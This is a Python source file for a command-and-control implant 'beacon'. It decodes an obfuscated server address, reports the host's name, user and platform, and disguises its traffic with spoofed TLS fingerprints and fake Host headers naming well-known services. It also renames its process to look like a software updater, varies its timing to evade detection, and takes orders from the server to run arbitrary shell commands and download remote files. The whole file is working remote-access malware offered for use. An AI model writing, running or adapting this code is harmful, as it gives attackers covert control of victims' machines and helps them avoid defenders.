#!/usr/bin/env python3
"""Agent beacon — periodic check-in with the C2 server."""

import sys
import os
import time
import uuid
import random
import json
import socket
import getpass
import logging
import platform
import subprocess
import base64
from datetime import datetime

log = logging.getLogger("beacon")

try:
    from shared.protocol import encrypt_data, decrypt_data
except ImportError:
    print("[!] Cannot find shared/protocol - C2 will not work")
    sys.exit(1)


# ── Configuration (obfuscated — decoded at runtime) ────────────────
_OBF_SERVER_URL = b"eHR0cDovL1lPVVIuU0VSVkVSLklQOjUwMDA="
_OBF_BEACON_EP  = b"YXBpL3N0YXR1cw=="
_OBF_UPLOAD_EP  = b"YXBpL3VwbG9hZA=="

SERVER_URL       = ""
BEACON_ENDPOINT  = ""
RESULT_ENDPOINT  = ""


def _init_config():
    """Decode base64 config strings at runtime."""
    global SERVER_URL, BEACON_ENDPOINT, RESULT_ENDPOINT
    SERVER_URL      = base64.b64decode(_OBF_SERVER_URL).decode()
    BEACON_ENDPOINT = base64.b64decode(_OBF_BEACON_EP).decode().lstrip("/")
    RESULT_ENDPOINT = base64.b64decode(_OBF_UPLOAD_EP).decode().lstrip("/")


def _build_url(endpoint: str) -> str:
    """Build a full C2 URL, stripping/adding slashes as needed."""
    return f"{SERVER_URL.rstrip('/')}/{endpoint.lstrip('/')}"


# ── Agent identity (generated per run) ────────────────────────────
_AGENT_ID      = uuid.uuid4()
_MASQUERADE_NAMES = [
    "python_updater.exe",
    "chrome_update_helper",
    "office_sync_service",
    "adobe_updater",
    "sys_monitor",
    "net_daemon",
]

_TLS_CLIENTS = [
    "chrome_112", "firefox_108", "safari_16_0",
    "chrome_110", "edge_111",
]

_FAKE_HOSTS = [
    "cdn.discordapp.com",
    "s3.amazonaws.com",
    "cloudfront.net",
    "firebase.googleapis.com",
    "slack.com",
    "fonts.googleapis.com",
]

# Beacon sleep window (adjustable via task)
SLEEP_MIN = 30
SLEEP_MAX = 120


# ── HTTP helpers ─────────────────────────────────────────────────

def _json_post(session, url: str, data: dict):
    """Send an encrypted JSON POST with a randomized Host header."""
    session.headers["Host"] = random.choice(_FAKE_HOSTS)
    try:
        payload = encrypt_data(json.dumps(data))
        resp = session.post(url, json={"data": payload}, timeout=15)
        if resp.status_code == 200:
            return resp.json()
    except Exception as exc:
        log.error("POST error: %s", exc)
    return None


# ── Beacon loop ───────────────────────────────────────────────────

def _agent_meta() -> dict:
    """Host metadata reported with every beacon."""
    return {
        "hostname": socket.gethostname(),
        "platform": platform.platform(),
        "user":     getpass.getuser(),
        "pid":      os.getpid(),
    }


def make_beacon(endpoint: str):
    """Encrypt the beacon payload and POST it to the given endpoint."""
    try:
        import tls_client
    except ImportError:
        log.error("tls_client not available — cannot beacon")
        return None

    client_id = random.choice(_TLS_CLIENTS)
    session   = tls_client.Session(client_identifier=client_id)
    url       = _build_url(endpoint)
    payload   = {"id": str(_AGENT_ID), "meta": _agent_meta()}
    return _json_post(session, url, payload)


def _beacon():
    """Check in with the server and dispatch any task it returns."""
    encrypted = make_beacon(BEACON_ENDPOINT)
    if encrypted is None:
        return

    try:
        decrypted = decrypt_data(encrypted.get("payload", ""))
        parsed    = json.loads(decrypted)
    except Exception as exc:
        log.error("Decryption error: %s", exc)
        return

    task = parsed.get("task")
    if task is not None:
        _dispatch_task(task)


# ── Download ──────────────────────────────────────────────────────

def download_file(url: str, save_as: str) -> bool:
    """Fetch a remote file to disk via tls_client."""
    try:
        import tls_client
    except ImportError:
        log.error("tls_client not available — cannot download")
        return False

    client_id = random.choice(_TLS_CLIENTS)
    session   = tls_client.Session(client_identifier=client_id)

    try:
        resp = session.get(url, stream=True, timeout=120)
        resp.raise_for_status()
        with open(save_as, "wb") as fh:
            for chunk in resp.iter_content(chunk_size=8192):
                if chunk:
                    fh.write(chunk)
    except Exception as exc:
        log.error("Download failed (%s): %s", url, exc)
        return False

    log.info("Downloaded %s -> %s", url, save_as)
    return True


# ── Result submission ───────────────────────────────────────────

def _post_result(result: str):
    """Encrypt the result and POST it back to the server."""
    try:
        import tls_client
    except ImportError:
        log.error("Cannot post result — no tls_client")
        return

    session = tls_client.Session(client_identifier=random.choice(_TLS_CLIENTS))
    data    = {"id": str(_AGENT_ID), "output": result}
    _json_post(session, _build_url(RESULT_ENDPOINT), data)


# ── Task execution ──────────────────────────────────────────────

def _execute_shell(command: str):
    """Run a shell command and post the output back."""
    try:
        result = subprocess.check_output(
            command, shell=True, stderr=subprocess.STDOUT, timeout=60
        )
        _post_result(result.decode().strip())
    except subprocess.TimeoutExpired:
        _post_result("[!] Command timed out")
    except subprocess.CalledProcessError as exc:
        _post_result(exc.output.decode().strip())
    except Exception as exc:
        _post_result(f"[!] Shell error: {exc}")


def _update_sleep(min_val=None, max_val=None):
    """Adjust the beacon sleep window (task-driven)."""
    global SLEEP_MIN, SLEEP_MAX
    new_min = min_val if isinstance(min_val, int) else 30
    new_max = max_val if isinstance(max_val, int) else 120
    SLEEP_MIN = max(1, new_min)
    SLEEP_MAX = max(SLEEP_MIN + 1, new_max)


# ── Beacon delay (layered timing evasion) ─────

def _compute_beacon_delay() -> int:
    """Compute the next beacon delay, clamped to 5 s – 7200 s."""
    hour = datetime.now().hour

    # Time-of-day baseline
    if hour in (1, 2, 3, 4, 5, 6):
        base_low, base_high = SLEEP_MIN * 6, SLEEP_MAX * 4
    elif hour in (0, 23):
        base_low, base_high = SLEEP_MIN * 3, SLEEP_MAX * 3
    else:
        base_low, base_high = SLEEP_MIN, SLEEP_MAX

    # Uniform jitter within range
    delay_range = base_high - base_low
    delay = base_low + random.randint(0, int(delay_range * 0.5))

    # Pareto spike (~15% chance)
    if random.random() < 0.15:
        spike = pareto_draw(scale=base_high * 2)
        delay = max(delay, int(spike))

    # Long sleep (~3% chance)
    if random.random() < 0.03:
        silence = random.randint(base_high * 2, base_high * 8)
        delay   = max(delay, silence)

    return max(5, min(delay, 7200))


def pareto_draw(scale: float, alpha: float = 1.5) -> float:
    """Draw from a Pareto distribution (power-law heavy tail)."""
    u = random.random()
    u   = max(u, 1e-10)
    return scale * (u ** (-1.0 / alpha))


# ── Task dispatcher ───────────────────────────────────────────────

def _download_and_report(d: dict):
    """Download a file and report the outcome back to the server."""
    url     = d.get("url", "")
    save_as = d.get("save_as", "downloaded.tmp")
    if download_file(url, save_as):
        _post_result(f"[+] Downloaded {url} -> {save_as}")
    else:
        _post_result(f"[!] Download failed: {url}")


_TASK_HANDLERS = {
    "shell"   : lambda d: _execute_shell(d.get("command", "")),
    "download": _download_and_report,
    "sleep"   : lambda d: _update_sleep(d.get("min"), d.get("max")),
}


def _dispatch_task(task_data: dict):
    """Parse the task type and dispatch to the handler."""
    task_type = task_data.get("type")

    if (handler := _TASK_HANDLERS.get(task_type)):
        handler(task_data)
    else:
        log.warning("Unknown task type: %s", task_type)


# ── Masquerade (rename process to blend in) ───────────────────────

def _masquerade():
    """Rename the running process to look like a boring system utility."""
    name = random.choice(_MASQUERADE_NAMES)

    if sys.platform == "linux":
        import ctypes
        try:
            PR_SET_NAME = 15
            libc = ctypes.CDLL("libc.so.6")
            libc.prctl.argtypes = [ctypes.c_int, ctypes.c_char_p,
                                   ctypes.c_ulong, ctypes.c_ulong,
                                   ctypes.c_ulong]
            libc.prctl.restype = ctypes.c_int
            libc.prctl(PR_SET_NAME, (name + "\x00").encode(), 0, 0, 0)
        except Exception:
            pass

    if sys.platform == "win32":
        import ctypes
        try:
            ctypes.windll.kernel32.SetConsoleTitleW(name)
        except Exception:
            pass

    # macOS has no prctl/console-title equivalent; argv[0] is all we get.
    if sys.argv and len(sys.argv) > 0:
        sys.argv[0] = name


# ── Main loop ────────────────────────────────────────────────────

if __name__ == "__main__":
    logging.basicConfig(level=logging.INFO,
                        format="[%(levelname)s] %(message)s")

    _init_config()
    _masquerade()

    log.info("Agent started (ID: %s...)", str(_AGENT_ID)[:8])
    log.info("Connects to: %s", BEACON_ENDPOINT)

    time.sleep(random.uniform(1, 5))

    while True:
        try:
            _beacon()
        except Exception as exc:
            log.error("Beacon error: %s", exc)

        delay = _compute_beacon_delay()
        time.sleep(delay)
